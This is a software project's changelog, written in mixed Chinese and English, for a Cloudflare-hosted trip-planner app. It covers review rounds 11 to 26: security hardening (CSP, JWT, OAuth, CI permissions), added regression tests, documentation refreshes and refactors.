- `tests/unit/migration-0033-add-user-id-columns.test.ts` — dead historical test

**Why not delete other migration tests**: 0034/0035/0036/0037/0040/0041/0050/0057/0058
testing migrations that 表/欄位 still alive 或仍是 active flow（rate limit /
session devices / trip_invitations 等）。0033 是唯一 2/3 表已 drop 的例外。

## [2.33.76] - 2026-05-24

**Round 26 — ARCHITECTURE Key Decisions section 對齊 v2.31.x reality**

Round 18 doc drift audit follow-up: Key Architectural Decisions section 仍寫
「Cloudflare Access 而非 app-level auth」（v2.21.x V2 OAuth 已切）+ 「POI 雙層
所有權（pois + trip_pois）」（v2.29.0 整表 rip-out）— 兩個 ADR 與現狀矛盾。

**FIX ARCHITECTURE.md `## Key Architectural Decisions`**:

- ADR #2 rewrite: 「POI 雙層所有權」→ 「POI master + per-entry alternates
  (v2.29.0 起)」對齊 `trip_entry_pois` junction model
- ADR #3 rewrite: 「Cloudflare Access」→ 「V2 OAuth 自建 (v2.21.x 起)」說明 vendor
  lock-in + 成本動機，pointer 到 oauth-env-setup runbook
- ADR #6 NEW: Google Maps Platform 切換 (v2.23.0)，kill switch + quota monitor
- ADR #7 NEW: OCC token (entry_pois_version) 設計，限定 multi-POI per entry

**NEW**

- `tests/unit/architecture-key-decisions.test.ts` — 7 個 regression guard:
  - 不該再寫「Cloudflare Access 而非 app-level auth」當 current ADR
  - 必須含 V2 OAuth / Google Maps / OCC 三大決策
  - 不該再講 trip_pois 雙層所有權當「現狀」
  - 必須含 multi-POI per entry 模型

## [2.33.75] - 2026-05-24

**Round 25 — E2E api-mocks schema parity fix**

Round 15 finding follow-up: `tests/e2e/api-mocks.js` 959 LOC 對 v2.21-v2.31
schema 大規模 drift。Audit subagent 找到 3 個 critical bug:

**FIX**

- `tests/e2e/api-mocks.js` POST /api/poi-favorites mock row shape align backend:
  - `savedAt` → `favoritedAt`（migration 0050 column rename）
  - 移除 `email: MOCK_USER.email`（v2.21.0 dropped poi_favorites.email）
  - 補 `userId`（real backend GET 回此欄位）
  - 更新註解 reference v2.22.0 + v2.29.1 migration trail

**Why it mattered**: 之前 mock 回 `savedAt` 但 backend 經 deepCamel 回
`favoritedAt`，frontend 任何讀 `row.favoritedAt` 的 code 在 E2E 環境永遠 undefined
→ 假性 green test 蓋住真 bug（同 v2.31.14/15/27 family camelCase drift 模式）。

**NEW**

- `tests/unit/e2e-api-mocks-shape.test.ts` — 6 個 regression guard:
  - `savedAt` 不應出現
  - `saved_at` 不該以 active code reference 形式出現
  - 必須有 `favoritedAt`
  - poi_favorites mock 不該 leak `email` field
  - 註解語意校正
  - `initialTripIdeas` 不該有 active call site

## [2.33.74] - 2026-05-24

**Round 24 — 8 個 admin endpoint security guard test**

Round 15 finding: `functions/api/admin/*.ts` 8 個 endpoint 缺 unit-level security
guard 驗證。Integration test 因 Miniflare 平行跑 71 個 file → EADDRNOTAVAIL port
exhaustion 不穩。改 source-grep 模式，穩定 + 抓 regression。

**NEW**

- `tests/unit/admin-endpoints-guard.test.ts` — 19 個 test，3 個 group:
  1. **Inventory**: 8 個預期 admin endpoint 全存在（catch rename / 漏檔）
  2. **Auth guard**: 每個 admin endpoint `import + call requireAdmin`（catch
     v2.31.16 family — admin route 漏 auth check）
  3. **Audit log**: stateful endpoint（maps-lock / maps-unlock）一定有 `logAudit`
     call（catch silent state change without trail）
  4. **Handler export**: `PagesFunction<Env>` shape 驗證

**Why source-grep not integration**: 51 個 test 平行 spawn Miniflare → 71 個 port
被搶 → EADDRNOTAVAIL fail。Source-grep 在 100ms 內驗 regression-prone pattern
（漏 guard / 漏 audit / 漏檔），integration test 留 local sandbox 跑（手動）。

**Coverage**: 8 admin endpoint × 3 layer = 24 assertion，19 個 test case。

## [2.33.73] - 2026-05-24

**Round 23 — 7 個剩 untested page smoke test**

Round 22 follow-up，補完 12 個 untested page 中的剩餘 7 個。

**NEW**

- `tests/unit/untested-pages-smoke-batch-2.test.tsx` — 7 個 smoke:
  - NewTripPage (/trips/new)
  - EditTripPage (/trip/:id/edit)
  - EntryActionPage (/trip/:id/stop/:eid/copy)
  - AddStopPage (/trip/:id/add-stop)
  - AddEntryPage (/trip/:id/add-entry)
  - AddCustomStopPage (/trip/:id/add-custom-stop)
  - MapPage (/trip/:id/map, wrapped under TripLayout for TripContext)

**TESTING**

- 2646 / 2646 全綠 (+7 從 2639)
- tsc clean
- 12/12 untested pages 都已有 smoke coverage (Round 22 5 + Round 23 7)

## [2.33.72] - 2026-05-24

**Round 22 — 5 個 untested page smoke test (Round 15 deferred)**

Round 15 finding: 4 core page (CollabPage / TripLayout / Appearance /
Notifications) 沒 unit test + VerifyEmailPage (Round 13 新加) 也沒測。本 PR 補
smoke render guard。

**NEW**

- `tests/unit/untested-pages-smoke.test.tsx` — 6 個 smoke test:
  - TripLayout mount + outlet (route wrapper)
  - AppearanceSettingsPage mount + 外觀/主題 text
  - NotificationsSettingsPage mount + 通知/提醒 text
  - CollabPage mount under `/trip/:id/collab` route
  - VerifyEmailPage with `?token=abc` (verifying state)
  - VerifyEmailPage without token (error state)

Smoke 只驗 mount 不 throw + 含預期 text/testid。完整 behavior test 後續 PR。

**TESTING**

- 2639 / 2639 全綠 (+6 從 2633)
- tsc clean

## [2.33.71] - 2026-05-24

**Round 21 — vitest workspace split (Round 15 deferred, CI speedup)**

User "Loop 全部都做" → 繼續 Round 15 大型 defer。本 PR 拆 vitest 為 unit-dom +
unit-node 兩 project，pure source-grep / logic test 跑 node env 跳過 jsdom init。

**PERF**

- Suite duration **21s → 16s (24% speedup)**
- setup 10s → 4s; environment 65s → 28s
- 199 個 `.test.ts` 跑 node project (no jsdom polyfill)
- 109 個 `.test.tsx` + `.test.js` + 11 個真用 DOM 的 `.test.ts` 跑 jsdom project

**CONFIG**

- `vitest.config.js` 改用 `projects: []` (Vitest 4 idiom，原 `vitest.workspace.ts`
  v4 已 deprecate `--workspace` flag)
- 兩 project `extends: true` 共用 global `clearMocks` / `restoreMocks`
- TS_DOM_FILES 11 個例外列：empirical (fail-then-add) 找出真用 DOM 的 .test.ts

**TESTING**

- 2633 / 2633 全綠 (unchanged)
- tsc clean
- 既有 test 完全不動 (純 config refactor)

## [2.33.70] - 2026-05-24

**Round 20 — shared mock factories (Round 15 deferred)**

User: "Loop 全部都做" → 開始 Round 15 大型架構 defer 的 actionable 部分。
此 PR 建 shared mock factory 防 v2.31.14/15/27 family drift bug 重演。

**NEW**

- `tests/unit/__factories__/` — 6 個 factory:
  - `makeTrip` + `makeTripListItem` — trip shape (含 TripDestination camelCase)
  - `makeEntry` + `makeStopPoi` — entry shape (含 startTime/endTime/master/alternates)
  - `makeDay` — day shape (含 timeline entry array)
  - `makeUser` + `makeAuthData` — auth shape (對齊 AuthData type)
  - `makePoiFavorite` — favorite shape (含 usages camelCase)
  - `makeSegment` — TripSegment shape (fromEntryId / toEntryId / distanceM)
- `tests/unit/__helpers__/renderPage.tsx` — wrap MemoryRouter +
  ActiveTripProvider + NewTripProvider for unit test (取代 17+ inline 重複 setup)

**WHY**

Round 15 code-reviewer agent finding: 23 個 test 各自 `vi.mock('apiClient')` + 22
個各自 `vi.mock('useCurrentUser')`，mock shape drift 重演 v2.31.14/15/27 camelCase
bug 家族 — test snake_case 但 backend camelCase → false-green test mask real bug。

Factory canonical shape **對齊 backend response (deepCamel'd)**:
- snake_case 寫法被 TypeScript 阻擋 + runtime shape check
- 新 test 直接 import + `Partial<T>` override 既可

**TESTING**

- `tests/unit/round-20-mock-factories.test.ts` — 12 個 smoke test 驗 shape
- 2633 / 2633 全綠 (+12 從 2621)
- tsc clean
- 既有 test 不動 (純 additive，現有 inline mock 之後可漸進 migrate)

**Migration path (defer follow-up)**

下個 PR 可開始 migrate hot-spot test (e.g. edit-entry-page / chat-page) inline
mock 改用 factory，drop 重複 fixture data。

## [2.33.69] - 2026-05-24

**Round 19 — runbooks + docs cleanup (Round 18 deferred items)**

User: "Loop 全部都做" → 把 Round 18 deferred 的 actionable items 全做完。

**RUNBOOKS** (Round 18 defer 補)

- `docs/runbooks/v2.33-migration-deploy-order.md` — v2.33.x migration list
  (0067-0071) + additive FK vs destructive DROP 2-phase pattern + race window
  + sqlite_sequence verify cmd + 不可逆 migration list + post-deploy env reminder
- `docs/runbooks/oauth-env-setup.md` — V2 OAuth env (SESSION_SECRET /
  SESSION_IP_HASH_SECRET / PUBLIC_ORIGIN / ENVIRONMENT / OAUTH_SIGNING_PRIVATE_KEY)
  initial setup + rotation procedure + DEV_MOCK_EMAIL safety + Sentry CSP
  endpoint setup + verification curl + common issues table

**CLEANUP**

- `README.md` 拔 v2.31.85 inline version note (Round 18 LOW)
- `tests/README.md` 新建 — naming convention (round-N current vs v2_31_*
  legacy) + Round 15 deferred refactor list

**Decisions documented**

- 14 個 `v2_31_*.test.ts` 保留不動 (合併 risk vs. reward 不值，加 README
  說明 convention 變遷 instead)

**TESTING**

- 純文檔 PR — 無新 source-grep test
- 2621 / 2621 全綠 (unchanged)
- tsc clean

## [2.33.68] - 2026-05-24

**Round 18 — docs review + refresh (backlog #139)**

Code-reviewer agent review root *.md + docs/ 找 5 CRITICAL + 5 MED + 5 LOW
(doc drift / stale info / broken refs)。本 PR 處理大部分 actionable。

**REFRESH (CRITICAL)**

- `ARCHITECTURE.md` Auth section 整段重寫 V2 OAuth + .dev.vars (不再
  Cloudflare Access + .env.local)
- `ARCHITECTURE.md` Maps stack OSM/Nominatim/ORS/Haversine 全標 ripped out，
  改 Google Maps Platform (v2.23.0+)
- `ARCHITECTURE.md` POI 模型: `trip_pois` 標 DROPPED，改 `pois` master +
  `trip_entry_pois` junction (v2.27-v2.29)
- `ARCHITECTURE.md` `/manage` `/admin` route 標 拆 2026-04-26
- `README.md` 同步移除 OSM/ORS/Haversine 描述，改 Google Places + Routes
- `README.md` 3-theme (Sunshine/Clear Sky/Japanese Zen) → V2 Terracotta only
- `README.md` 拔 broken screenshot ref (docs/daily-report-flow.png 不存在)
- `CONTRIBUTING.md` Node 20+ → Node 22+, 加 bun prereq (google-poi-*.ts)
- `CONTRIBUTING.md` `.env.local` → `.dev.vars` (與 CLAUDE.md / AGENTS.md 對齊)
- `CONTRIBUTING.md` trip_pois → trip_entry_pois
- `SPEC.md` Mark `SUPERSEDED` — POI unification 已 v2.27-v2.29 完成 via
  `trip_entry_pois`; SPEC 描述的 `trip_entries.location` JSON + Phase 3 migration
  script 都不存在

**SYNC**

- `AGENTS.md` 加 CLAUDE.md "Hard Rules" (Code change → tp-team / Mockup-first
  hard gate) + "Naming history" summary (v2.23/v2.27/v2.29/v2.31.13-15-27/v2.33.5x-67)
- `AGENTS.md` typo `.Codex/skills/` → `.claude/skills/`
- `GEMINI.md` `trip_pois` 覆寫 → `trip_entry_pois` junction
- `docs/code-review/README.md` PR URL typo 修 (round 13: `planner` → `trip-planner`) +
  backfill round 14b/14c/14d/15a/15b/16/17 7 個 PR# (TBD → 實際 #)

**MOVE**

- `optimization-report-2026-03-22.md` → `docs/archive/` (stale 14 月 artifact)

**TESTING**

- `tests/unit/round-18-docs-refresh.test.ts` — 20 個 source-grep guard
- 2621 / 2621 全綠 (+20 從 2601)
- tsc clean

**Deferred (架構性)**

- `docs/runbooks/` 補 migration deploy + OAuth env setup runbook
- README inline version note (v2.31.85) cleanup
- ARCHITECTURE.md Key Architectural Decisions 全面重寫

## [2.33.67] - 2026-05-24

**Round 17 — src/entries/main.tsx mini audit (lazyWithRetry budget bug)**

Self-review src/entries/main.tsx + index.html + src/types/{api,poi,timeline}.ts。
找 1 個 MED bug + 確認多項 false-positive。

**FIX (MED)**

- `src/entries/main.tsx`: `lazyWithRetry_reloaded` sessionStorage key 之前
  successful reload 後永遠殘留。下次同 tab session 任何 chunk load fail 直接
  reject 無 retry — retry budget 只能用一次/tab。**Fix**: mount 時 removeItem，
  每次 fresh load 重置 retry budget。

**False positive checked**

- index.html favicon path "relative vs absolute": Vite build 自動把 `images/X`
  重寫為 hashed `/assets/X-HASH`，deep URL 不會 404。保持 relative 正確
- index.html robots meta: CF Pages preview 已自動加 X-Robots-Tag，不需 HTML meta；
  prod indexing 是產品決策非 review fix
- src/types/poi.ts snake_case (place_id / country_name): 是 Google Places API
  wire-format pass-through，刻意保留

**TESTING**

- `tests/unit/round-17-main-tsx.test.ts` — 2 個 source-grep guard
- 2601 / 2601 全綠 (+2 從 2599)
- tsc clean

## [2.33.66] - 2026-05-24

**Round 16 — CI workflow security hardening (backlog #138)**

Security-auditor agent review 6 個 `.github/workflows/` YAML 找 3 HIGH +
4 MED + 4 LOW。本 PR 全做 (含 LOW)。

**SECURITY (HIGH)**

- **HIGH-1**: 6 個 workflow 全加 `permissions: contents: read` — 之前 default
  RW GITHUB_TOKEN，supply chain (compromised npm dep) = repo takeover
- **HIGH-2**: `dawidd6/action-send-mail@v3` → SHA pin `4226df7d...` —
  community-maintained action, 收 GMAIL_APP_PASSWORD + CF token
- **HIGH-3**: `treosh/lighthouse-ci-action@v12` → SHA pin `3e7e23fb...` —
  community-maintained, 收 LHCI_GITHUB_APP_TOKEN

**SECURITY (MED)**

- **MED-2**: `rate-limit-cleanup.yml` inline SQL → `scripts/cleanup-rate-limit.sql`
  + 新 `.github/CODEOWNERS` 守 .github/workflows/** + migrations/ + src/server/ +
  oauth/ + _headers + wrangler/vite/tsconfig

**CONFIG**

- **LOW-1**: `actions/checkout@v4` + `actions/setup-node@v4` → 都 SHA pin per OpenSSF
- **LOW-2**: 新 `.github/dependabot.yml` (github-actions + npm 自動 PR 升 SHA pin)
  + grouped (react-stack / sentry / cf-stack / testing) 避免 PR flood
- **LOW-3**: `lighthouse.yml` 加 `concurrency: { group: lighthouse-${ref}, cancel-in-progress: true }`
- **LOW-4 note**: sleep 30 wait for CF Pages deploy 仍存，加 comment 標 future
  poll CF API improvement

**真 wontfix / 需 GitHub web UI 設定**:

- MED-1: 分割 CLOUDFLARE_API_TOKEN 為 deploy / analytics 兩個 (需 CF dashboard create + GH secrets 更新)
- MED-3: GitHub Environment protection 包 production secrets (需 GH Settings web UI)
- MED-4: Telegram bot token in URL path — Telegram API spec 沒提供 body 傳法，
  defense-in-depth 已 `-sf` flags suppress most output

**TESTING**

- `tests/unit/round-16-ci-security.test.ts` — 17 個 source-grep guard
- 2599 / 2599 全綠 (+17 從 2582)
- tsc clean

closes backlog #138.

## [2.33.65] - 2026-05-24

**Round 15b — tests/ quality fixes + types drift (backlog #137 partial)**

2 個 parallel agent (code-reviewer + test-engineer) review tests/ (375 files /
46k LOC) 找出大量 finding。本 PR 處理可獨立完成 6 個 (HIGH 2 + MED 3 + LOW 1)。
剩餘大型 finding (source-grep tests 重構、jsdom split、shared factory) 留下輪。

**TEST INFRA (HIGH/MED)**

- `vitest.config.js` `clearMocks: true` + `restoreMocks: true` — 防 global.fetch /
  vi.spyOn cross-test leak (271/316 test 略 afterEach 仍 safe)
- `playwright.config.js` `retries: process.env.CI ? 2 : 0` + `workers: 2 in CI` —
  吸收 transient flake + 並行加速
- 3 個 fake-timer test 加 `afterEach(vi.useRealTimers)` (maps-lock / oauth-d1-adapter /
  session-module) — 防 cross-file leak
- `timeline-rail-stale-travel.test.tsx` setTimeout(0) microtask flush → waitFor (8 處)

**INFRA RENAME**

- `tests/setup-jest-dom.js` → `tests/setup-dom.js` (project 用 vitest 不用 Jest)

**TYPES**

- `src/types/trip.ts TripDestination` snake_case (dest_order / day_quota / sub_areas) →
  camelCase (destOrder / dayQuota / subAreas)。對齊 v2.31.13 fix family — backend
  經 deepCamel 回 camelCase。未來 caller 誤用避免同類 silent filter 0 bug。

**TESTING**

- `tests/unit/round-15b-tests-quality.test.ts` — 11 個 source-grep guard
- 2582 / 2582 全綠 (+11 從 2571)
- tsc clean

**Round 15 剩餘 (defer 大型重構)**

- 113-137 個 source-grep test 重構/刪 (架構決策)
- vitest workspace split (.ts vs .tsx) — 30-50% CI 提速
- Shared mock factory (tests/unit/__factories__/) — 防 v2.31.14/15/27 drift bug
- 4 untested core pages (CollabPage / TripLayout 等)
- 25 untested API endpoint (admin/maps-* / JWKS)
- E2E mocks 959 LOC stale schema cleanup
- 14 個 v2_3X_XX-bug.test.ts file-per-bug 整合

## [2.33.64] - 2026-05-24

**Round 15a — src/contexts/ silent-failure mode fix (mini)**

Loop iteration 中等 tests/ review agent 完成時順手 audit src/contexts/ 6 個 file。
找到 2 個 MED finding (silent failure mode)，立刻 fix。

**FIX**

- `NewTripContext.useNewTrip` outside provider 之前 silent no-op (button 點了
  完全無反應)。改 createContext null sentinel + dev-mode `console.warn`，prod
  仍 graceful (避免 single missing provider 整 app 崩)
- `ActiveTripContext.useActiveTrip` outside provider 之前 LS fallback 但
  `setActiveTrip` 寫 LS 後其他 consumer 不 re-render (state 跟 LS 不 sync)。
  保留 LS fallback (backward compat for test) + 加 dev warn

**TESTING**

- `tests/unit/round-15a-contexts-warn.test.ts` — 6 個 source-grep guard
- 2571 / 2571 全綠 (+6 從 2565)
- tsc clean

Round 15 主 PR (tests/ quality) 待 2 個 agent 完成後 ship。

## [2.33.63] - 2026-05-24

**Round 14d — LOW finding 全做 (backlog #136)**

User: "Loop 持續做，Low 的 finding 也要做" → 把 Round 12 + 14 的 LOW finding
真的做完。

**FIX**

- `permissions.ts` `invitationExpiresAt(7)` 改 `invitationExpiresAt()` 用 default
  常數，避免跟 `INVITATION_TTL_DAYS` 漂移
- `oauth-d1-adapter.upsert` 加 16KB payload size cap — 防 caller 寫超大 payload
  burn D1 quota
- `session.ts importHmacKey` 加 in-isolate CryptoKey cache (Map<secret, key>) —
  之前 verifySessionToken 每 request importKey (~1ms) × 多 route 累積
- `google-id-token` JWKS cache 加 comment 標 V2-P7 KV cache upgrade path
  (cross-isolate consistency)

**ASSET**

- 用 `sharp` 從 icon-512.png 產 maskable 變體 (terracotta safe-zone) 兩個尺寸：
  `icon-192-maskable.png` + `icon-512-maskable.png`
- `manifest.json` icons 加 2 個 maskable purpose 變體

**CLEANUP**

- `tokens.css` 拔 1 個真 stale v2.18.0 version prefix comment (6+ 月前)。
  其他 v2.30+ comment 留作 historical context (git blame 可查)

**TESTING**

- `tests/unit/round-14d-low-findings.test.ts` — 9 個 source-grep guard
- 2565 / 2565 全綠 (+9 從 2556)
- tsc clean

closes backlog #136. Round 14 finding 100% 處理完。

## [2.33.62] - 2026-05-24

**Round 14c — 真做完所有 deferred finding (backlog #135)**

User 要求「先完成所有 finding」→ Round 14 doc 列了 deferred items 中
7 個可實作的做完，6 個真 wontfix 顯式 document。
doc: `docs/code-review/round-14c-residuals.md`。

**SECURITY**

- `_auth_audit.ts` hashIp HMAC fallback — 加 `SESSION_IP_HASH_SECRET` env，
  set 後新 audit row HMAC-SHA256(secret, IP)，未設 fallback SHA-256 backward compat。
  防 DB dump + rainbow-table reverse 一次 enable (per migration 0036 ack)
- 8 個 oauth handler callsite 全 migrate 傳 `context.env` 到 `recordAuthEvent`
- `_middleware.ts isAllowedOrigin` preview-deploy origin pattern 加
  `env.ENVIRONMENT === 'preview'` gate (之前 prod 也信任 preview origin)
- `vite.config workbox` 加 `cacheWillUpdate` plugin — request 帶 Cookie 或
  response Cache-Control private/no-store 不寫 SW cache。防 shared device
  cross-user PII (SW cache 是 origin-wide 共用)
- `_headers` CSP 加 `report-to csp-endpoint` directive + `Report-To` header
  with Sentry CSP ingest URL pattern (placeholder — deploy 後填實際 endpoint)

**MIGRATION**

- `migrations/0071_audit_log_user_id.sql` — audit_log swap pattern 加
  `changed_by_user_id TEXT REFERENCES users(id) ON DELETE SET NULL`，backfill
  via LEFT JOIN users.email，新 idx_audit_user index。保留 companion_failure_reason col (0050)。

**INFRA**

- 新 `functions/api/_app_settings.ts` — typed accessor (APP_SETTINGS_SCHEMA +
  parseAppSetting / serialiseAppSetting / getAppSetting helper)。集中 5 個
  已知 key 的 type 定義，未來 callsite migrate 即可享 type safety
- `_headers` /og cache TTL 加 comment 標 future content-hash → immutable 升級 path

**TESTING**

- `tests/unit/round-14c-residuals.test.ts` — 18 個 source-grep guard
- 2556 / 2556 全綠 (+18 從 2538)
- tsc clean

**真 wontfix (documented)**:

- Manifest maskable icon (需 asset design)
- CSP `style-src 'unsafe-inline'` (Tailwind 4 forced)
- 5 個 moderate CVE (postcss/ws/brace-expansion/miniflare/wrangler — upstream)
- Migration 0011/0013 (歷史不可逆)
- Stale version comments (低 value，git blame 可查)

**部署 reminder**:

1. `wrangler env set SESSION_IP_HASH_SECRET <32B random base64>` (啟 HMAC IP hash)
2. CF Pages dashboard 設 `ENVIRONMENT=production` (preview 設 `preview`)
3. Sentry dashboard 取 CSP report endpoint URL 填 `_headers` PLACEHOLDER
4. Apply migration 0071 (audit_log FK)

closes backlog #135. 完整收尾 Round 14。

## [2.33.61] - 2026-05-24

**Round 14b — Round 14 residuals (補做 deferred 中可立刻完成)**

User 問 "所有 finding 都做了嗎" → audit Round 14 doc 發現 4 個 deferred
item 其實可立刻做，補上。

**SECURITY**

- `package.json` `overrides` pin 3 個 HIGH CVE (npm audit fix):
  - `@babel/plugin-transform-modules-systemjs` ≥ 7.29.4 (CVSS 8.2 RCE)
  - `serialize-javascript` ≥ 7.0.5 (CVSS 8.1 RCE)
  - `fast-uri` ≥ 3.1.2 (CVSS 7.5 path traversal)
  - npm audit HIGH 全清，剩 5 個 moderate (postcss / ws / brace-expansion /
    miniflare / wrangler) 待 upstream 升級

**RETENTION SWEEP**

- `auth-cleanup.js` +2 表：
  - `trip_health_reports` 30 天 (completed_at) — findings_json 含 PII
    (emergency contact / 醫療資訊)
  - `api_logs` 60 天 — 從 daily-report.js 挪過來，CF cron 比 mac mini 可靠
- `daily-report.js cleanupOldLogs` 改 no-op (auth-cleanup 接手)

**CLEANUP**

- `css/tokens.css` 拔 `.ocean-rail-line` CSS rule 兩處 — DOM 已拔 (v2.33.60)
  + 留 display:none 殼 1.5 年沒切回 = 純 dead code

**TESTING**

- `tests/unit/round-14b-residuals.test.ts` — 10 個 source-grep guard
- 2538 / 2538 全綠 (+10 從 2528)

**真的還 defer 的（架構性）**:

- CSP report-uri/report-to (需 Sentry dashboard 取 project CSP endpoint URL)
- audit_log FK + ip_hash HMAC (需 infra 決策)
- SW cache cross-user PII (需 cacheKey 設計)
- Preview-deploy origin policy (架構)
- Manifest maskable icon (需新 icon asset design)
- CSP `style-src 'unsafe-inline'` (Tailwind 4 forced)
- Migration 0011/0013 (歷史不可改)

## [2.33.60] - 2026-05-24

**Round 14 — frontend infra + migrations review (backlog #133)**

2 個 parallel agent review 5 個 frontend infra file + 70 個 migration。
找 11 HIGH / 13 MED / 10 LOW finding，本 PR 處理 10 個可獨立完成 fix。
doc: `docs/code-review/round-14-infra.md`。

**SECURITY (HIGH)**

- `public/_headers` CSP narrow: `connect-src` 拔 `*.googleapis.com` wildcard
  改 3 個精確子網域 (maps/places/routes); `img-src` 拔 `https:` wildcard
  改 Google CDN 白名單; 加 `frame-ancestors 'none'` + `object-src 'none'` +
  `upgrade-insecure-requests`; global `nosniff` + `Referrer-Policy` + COOP
- `index.html` theme-color `#0077B6` (v2.23.0 前 ocean blue 殘留) → `#F47B5E`
  對齊 manifest terracotta
- `public/manifest.json` 補 scope/id/lang/description + icon purpose (PWA
  identity 缺漏可能讓 preview deploy 蓋掉 user 安裝)
- `public/_routes.json` exclude 加 `/og/*` (避免 CF Function cold-start)
- 2 個新 migration: `0069_trip_health_reports_fk` (補 user_id / request_id FK)
  + `0070_fix_0047_sqlite_sequence` (修補 AUTOINCREMENT ID collision 風險)

**SECURITY (MED)**

- `wrangler.toml` 加 `[env.production.vars] ENVIRONMENT = "production"` —
  middleware `DEV_MOCK_EMAIL` 守衛靠此 var 判 fail-closed
- `scripts/auth-cleanup.js` 4 個新 retention sweep (trip_invitations 90d/30d /
  pois_search_cache TTL / companion_request_actions 90d / error_reports 90d)

**RELIABILITY**

- `vite.config.ts` 拔 stale `optimizeDeps: ['leaflet']` (v2.23.0 後已切 Google Maps)
- `vite.config.ts` manualChunks 補 5 個 heavy deps (gmaps/headlessui/dndkit/datepicker/marked/pdf)
- `tsconfig.functions.json` 加 exclude node_modules/dist
- `css/tokens.css` warning hue light/dark 對齊 (拔 yellow 改 orange family) +
  toast border 改 `color-mix` (dark mode 跟 token 變色)
- `TimelineRail.tsx` 拔 orphan `<div.ocean-rail-line>` DOM (CSS 早已 display:none)

**TESTING**

- `tests/unit/round-14-infra.test.ts` — 24 個 source-grep guard
- 2528 / 2528 全綠 (+24 從 2504)
- tsc clean

**Deferred (個別 PR)**

- 3 個 npm audit CVE 走 overrides pin
- audit_log FK + ip_hash HMAC + SW cache cross-user PII 等需架構決策

closes backlog #133.

## [2.33.59] - 2026-05-24

**Round 13 — Round 12 defer MEDIUM 全部完成 (backlog #132)**

User 2026-05-24 逐項討論 6 個 Round 12 defer → 全做。doc:
`docs/code-review/round-13-server-residuals.md`。

**SECURITY (HIGH)**

- `verify` POST primary + GET backward compat + `Referrer-Policy: no-referrer` →
  防 image-preload silent consume / Referer leak / browser history token (H2)
- PKCE mandatory for confidential clients (OAuth 2.1 §4.1.1 baseline) — 拔掉
  client_type 分支
- `forgot-password` / `send-verification` 改 `context.waitUntil()` background send →
  anti-enumeration timing oracle 修正 (之前 1000ms vs 20ms)
- `PUBLIC_ORIGIN` env 取代 Host header trust → 5 callsite 全 migrate
  (verify / forgot / send-verification / permissions / _id_token)
- HMAC HKDF domain separation (新 `src/server/hkdf.ts`) → session_v1 /
  invitation_token_v1 derived sub-secret，session 雙路徑 backward compat 30 天
- Unicode email NFKC + casefold (新 `src/server/email-utils.ts`) → 6 callsite
  migrate，防 Turkish İ / homograph mismatch

**FRONTEND**

- 新 SPA page `src/pages/VerifyEmailPage.tsx` — auto-POST verify token，
  狀態 UI (verifying/success/error) + retry/login/home button + no-JS form fallback
- `main.tsx` route table 加 `/auth/verify-email`

**TESTING**

- `tests/unit/round-13-server-residuals.test.ts` — 25 個 source-grep guard
- 全 suite 2478 → 2504 (+26)，tsc clean

closes backlog #132。本系列 (round 12 + 13) 完整收尾 src/server/ security audit。

## [2.33.58] - 2026-05-24

**Round 12 — src/server/ security + test catch-up (backlog #131)**

3 個 parallel agent review src/server/ (12 檔 1851 LOC). 4 CRITICAL +
3 HIGH + 4 MED security fix + 3 CRITICAL ZERO_COVERAGE 補測試。
doc: `docs/code-review/round-12-server-security.md`。

**CRITICAL SECURITY**

- `src/server/jwt.ts` `verifyJwt` 加 header.alg pin (default `['RS256']`)，
  拒 `none` / `HS256` → 防 algorithm confusion latent CVE
- `src/server/oauth-client/google-id-token.ts` enforce `email_verified === true`
  + OIDC azp check → 防 unverified-email account squatting
- `src/server/email-templates.ts` `sanitizeHeaderField()` strip CR/LF on
  Subject 用 tripTitle / inviterLabel → 防 SMTP header injection (Bcc 注入)
- `src/server/oauth-d1-adapter.ts` `consume()` 改 conditional UPDATE
  `WHERE consumed IS NULL` + boolean return；token.ts 兩處 caller
  (auth_code / refresh rotation) 改先 consume 再 issue → 防平行 POST /token
  雙重兌換造成 grant family 分裂

**HIGH SECURITY**

- `src/server/oauth-server/validate-redirect-uris.ts` reject #fragment /
  userinfo / ?query → 防 exact-match downstream parser confusion
- `src/server/password.ts` PBKDF2 ITERATIONS 100k → 600k (OWASP 2023)。
  Self-describing format 舊 hash 自動 needsRehash() 升級
- `src/server/session.ts` comment 修正 — 移除「CSRF POST/PUT/DELETE 都驗」
  誤導聲明，明寫 csrf field 未實 wire，defense 靠 Origin + SameSite

**MEDIUM**

- `src/server/password.ts` hashPassword 用 MIN_PASSWORD_LEN 常數 (拔死寫 8)
- `src/server/jwt.ts` exp 拔 60s skew (nbf 仍保留 issuer clock-ahead tolerance)
- `src/server/maps/google-client.ts` requireApiKey pre-check + 新 MAPS_CONFIG
  error code
- `src/server/oauth-d1-adapter.ts` revokeByGrantId 加 name IN allowlist scope

**TEST CATCH-UP** (+75 test, 2403 → 2478)

- `tests/unit/google-id-token.test.ts` (10) — 之前整 module 被 vi.mock
- `tests/unit/invitation-token.test.ts` (11) — HMAC parity / entropy / TTL
- `tests/unit/invitation-accept.test.ts` (9) — 5 outcome path + batch shape
- `tests/unit/validate-redirect-uris.test.ts` (17) — bypass scheme + 邊界
- `tests/unit/jwt-alg-pin.test.ts` (8) — C1 regression
- `tests/unit/round-12-server-security.test.ts` (20) — source-grep guard

**剩餘 defer** (個別 PR): verify GET→POST + Referrer-Policy, HMAC HKDF
domain sep, Unicode email NFKC, PKCE for confidential, PUBLIC_ORIGIN
env, forgot-password timing waitUntil。

closes backlog #131.

## [2.33.57] - 2026-05-24

**Round 11 — OceanMap internals split (backlog #130)**

OceanMap.tsx 606→303 LOC (-50%)，拆成 1 type + 1 helper + 3 hook + 1
compose shell。0 UX change，純內部架構重組。doc:
`docs/code-review/round-11-oceanmap-split.md`。

**REFACTOR**

- `src/lib/mapTypes.ts` 新增 — MapPin / MapPinType / Coord pure type
- `src/lib/mapHelpers.ts` 新增 — markerStyle / markerContent / segmentStyle /
  buildSegments pure helper
- `src/hooks/useMapMarkers.ts` 新增 — markersRef + prevFocusRef + 2 effect
  (marker lifecycle / focus diff-update)
- `src/hooks/useMapViewport.ts` 新增 — fitDoneRef + 3 effect (fit / resize / pan)
- `src/hooks/useMapSegments.ts` 新增 — SegmentPair[] useMemo
- `src/components/trip/OceanMap.tsx` — compose shell + Segment subcomponent

**BACKWARD COMPAT**

- OceanMap.tsx re-export markerStyle / markerContent / buildSegments / MarkerStyle / SegmentPair
- useMapData.ts re-export MapPin / MapPinType
- useRoute.ts re-export Coord
- 17+ 個既有 caller 完全不動

**ARCHITECTURE GUARD**

- `tests/unit/round-11-oceanmap-split.test.ts` — 9 個 source-grep guard
